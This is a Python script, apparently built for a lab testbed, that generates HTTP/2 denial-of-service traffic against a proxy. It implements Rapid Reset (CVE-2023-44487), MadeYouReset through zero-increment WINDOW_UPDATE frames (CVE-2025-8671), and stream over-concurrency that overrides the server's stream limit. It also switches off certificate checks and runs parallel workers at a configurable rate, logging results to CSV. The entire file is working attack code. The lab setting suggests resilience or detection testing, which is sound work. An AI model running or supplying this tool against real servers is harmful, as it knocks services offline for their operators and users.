#!/usr/bin/env python3
import argparse
import asyncio
import csv
import ssl
import struct
import time
import h2.config
import h2.connection
import h2.errors
import h2.settings


def now_ms():
    return int(time.time() * 1000)

def build_zero_window_update(stream_id):
    # [RFC 9113 Sec 6.9 / CVE-2025-8671] 9-byte frame header (Length=4, Type=0x08 WINDOW_UPDATE, Flags=0)
    # + 4-byte 0 increment; illegal on a stream, forcing the server to emit RST_STREAM (PROTOCOL_ERROR).
    header = struct.pack("!IBBI", 4, 0x08, 0x00, stream_id & 0x7FFFFFFF)
    return header + b"\x00\x00\x00\x00"


async def open_h2_socket(host, port):
    # [RANDOM] Disable CA check for offline self-signed cert while keeping TLS 1.3 + ALPN 'h2'
    ssl_ctx = ssl.create_default_context()
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    ssl_ctx.set_alpn_protocols(["h2"])

    reader, writer = await asyncio.open_connection(host, port, ssl=ssl_ctx)
    conn = h2.connection.H2Connection(
        config=h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    )
    conn.initiate_connection()
    writer.write(conn.data_to_send())
    await writer.drain()

    # Read initial server SETTINGS frame so HPACK/stream state is synchronized
    data = await asyncio.wait_for(reader.read(65536), timeout=2.0)  # [RFC 9113 Sec 6.9.2] 64 KiB window
    if data:
        conn.receive_data(data)
        writer.write(conn.data_to_send())
        await writer.drain()

    # [CVE-2023-44487] Override local peer MAX_CONCURRENT_STREAMS in `h2` so over-concurrency can exceed 100
    conn.remote_settings[h2.settings.SettingCodes.MAX_CONCURRENT_STREAMS] = 1000000
    conn.remote_settings.acknowledge()  # Apply pending override immediately so send_headers() allows >100 streams
    return reader, writer, conn


async def attack_sampler(args, stats, stop_event, csv_writer, csv_file):
    # [RANDOM] 100ms periodic telemetry sampling for time-series attack RPS and concurrency plots
    last_sent = 0
    last_t = time.perf_counter()
    while not stop_event.is_set():
        await asyncio.sleep(0.1)
        now_t = time.perf_counter()
        dt = max(now_t - last_t, 1e-6)
        cur_sent = stats["sent"]
        rps = (cur_sent - last_sent) / dt
        csv_writer.writerow([
            now_ms(), -1, "SAMPLE", args.mode,
            cur_sent, stats["reconnects"], stats["active_conns"], f"{rps:.2f}"
        ])
        csv_file.flush()
        last_sent = cur_sent
        last_t = now_t


async def attack_worker(worker_id, args, stats, stop_event, csv_writer):
    req_headers = [
        (":method", "GET"),
        (":path", args.path),
        (":scheme", "https"),
        (":authority", f"{args.host}:{args.port}"),
    ]
    interval = (1.0 / args.rate) if args.rate > 0 else 0.0

    while not stop_event.is_set():
        if args.streams > 0 and stats["sent"] >= args.streams:
            break

        reader = writer = conn = None
        connected = False
        try:
            reader, writer, conn = await open_h2_socket(args.host, args.port)
            connected = True
            stats["reconnects"] += 1
            stats["active_conns"] += 1
            csv_writer.writerow([
                now_ms(), worker_id, "CONNECT", args.mode,
                stats["sent"], stats["reconnects"], stats["active_conns"], "0.00"
            ])

            while not stop_event.is_set():
                if args.streams > 0 and stats["sent"] >= args.streams:
                    break

                stream_id = conn.get_next_available_stream_id()
                conn.send_headers(stream_id=stream_id, headers=req_headers, end_stream=True)

                if args.mode == "rapid-reset":
                    # [RFC 9113 Sec 6.4 / CVE-2023-44487] Immediate client RST_STREAM (CANCEL = 0x08)
                    conn.reset_stream(stream_id, error_code=h2.errors.ErrorCodes.CANCEL)
                    writer.write(conn.data_to_send())
                    await writer.drain()
                elif args.mode == "madeyoureset":
                    # [CVE-2025-8671] Flush HEADERS first (for Phantom Streams), then 0-increment WINDOW_UPDATE (for SERVER_RST)
                    writer.write(conn.data_to_send())
                    await writer.drain()
                    await asyncio.sleep(0.001)  # [RANDOM] 1ms gap so proxy processes HEADERS before WINDOW_UPDATE(0)
                    writer.write(build_zero_window_update(stream_id))
                    await writer.drain()
                else:
                    # [OVER-CONCURRENCY] Send HEADERS without resetting to exceed peer stream limit (100)
                    writer.write(conn.data_to_send())
                    await writer.drain()

                stats["sent"] += 1

                # Drain any incoming server GOAWAY / RST_STREAM without blocking dispatch
                try:
                    incoming = await asyncio.wait_for(reader.read(4096), timeout=0.0001)
                    if not incoming:
                        break  # Server closed connection; reconnect in outer loop
                except asyncio.TimeoutError:
                    pass

                if interval > 0:
                    await asyncio.sleep(interval)
                elif stats["sent"] % 50 == 0:  # [RANDOM] Yield event loop every 50 frames so workers share CPU
                    await asyncio.sleep(0)

        except Exception:
            await asyncio.sleep(0.01)  # [RANDOM] 10ms backoff before reconnecting if proxy drops socket
        finally:
            if connected:
                stats["active_conns"] = max(0, stats["active_conns"] - 1)
                csv_writer.writerow([
                    now_ms(), worker_id, "DISCONNECT", args.mode,
                    stats["sent"], stats["reconnects"], stats["active_conns"], "0.00"
                ])
            if writer:
                try:
                    writer.close()
                    await writer.wait_closed()
                except Exception:
                    pass


async def run_attack(args):
    stats = {"sent": 0, "reconnects": 0, "active_conns": 0}
    stop_event = asyncio.Event()
    start = time.perf_counter()

    csv_file = open("/home/ubuntu/attack_events.csv", "w", newline="")
    csv_writer = csv.writer(csv_file)
    csv_writer.writerow([
        "timestamp_ms", "worker_id", "event", "mode",
        "sent_total", "reconnects", "active_conns", "current_rps"
    ])
    csv_writer.writerow([now_ms(), -1, "ATTACK_START", args.mode, 0, 0, 0, "0.00"])
    csv_file.flush()

    sampler_task = asyncio.create_task(
        attack_sampler(args, stats, stop_event, csv_writer, csv_file))
    workers = [
        asyncio.create_task(attack_worker(i, args, stats, stop_event, csv_writer))
        for i in range(args.connections)
    ]

    if args.duration > 0:
        await asyncio.sleep(args.duration)
        stop_event.set()

    await asyncio.gather(*workers, return_exceptions=True)
    sampler_task.cancel()
    elapsed = max(time.perf_counter() - start, 1e-6)
    rps = stats["sent"] / elapsed

    csv_writer.writerow([
        now_ms(), -1, "ATTACK_END", args.mode,
        stats["sent"], stats["reconnects"], stats["active_conns"], f"{rps:.2f}"])
    csv_file.flush()
    csv_file.close()

    summary = (
        f"MODE={args.mode} "
        f"CONNECTIONS={args.connections} "
        f"SENT={stats['sent']} "
        f"RECONNECTS={stats['reconnects']} "
        f"ELAPSED_S={elapsed:.2f} "
        f"RATE_RPS={rps:.2f}"
    )
    print(f"[ATTACK] {summary}", flush=True)
    with open("/home/ubuntu/attack_profile.log", "w") as f:
        f.write(summary + "\n")
    burst_verdict = "ATTACK_BURST_PASS" if (stats["sent"] >= 500 and elapsed <= 15.0) else "ATTACK_BURST_LOW"
    with open("/home/ubuntu/attack_history.log", "a") as f:
        f.write(f"{now_ms()} {summary} {burst_verdict}\n")


def main():
    parser = argparse.ArgumentParser(description="HTTP/2 Resource Exhaustion Frame Generator")
    parser.add_argument("--host", default="192.168.10.2", help="Target proxy IP")  # [TOPOLOGY] Proxy IP
    parser.add_argument("--port", type=int, default=8443, help="Target proxy TLS port")  # [OS] Unprivileged port (>1023)
    parser.add_argument("--path", default="/api/data", help="Target endpoint path")
    parser.add_argument(
        "--mode",
        choices=["rapid-reset", "over-concurrency", "madeyoureset"],
        default="rapid-reset",
        help="Attack framing variant",
    )
    parser.add_argument("--connections", type=int, default=4, help="Parallel TLS connections")  # [RANDOM] 4 concurrent sockets
    parser.add_argument("--streams", type=int, default=0, help="Total streams to send (0 = unlimited until duration)")
    parser.add_argument("--rate", type=float, default=250.0, help="Target streams/sec per connection (0 = max speed)")  # [RANDOM] 250 rps/conn = 1,000 rps total
    parser.add_argument("--duration", type=int, default=10, help="Attack duration in seconds")  # [RANDOM] 10s attack window
    args = parser.parse_args()
    try:
        asyncio.run(run_attack(args))
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
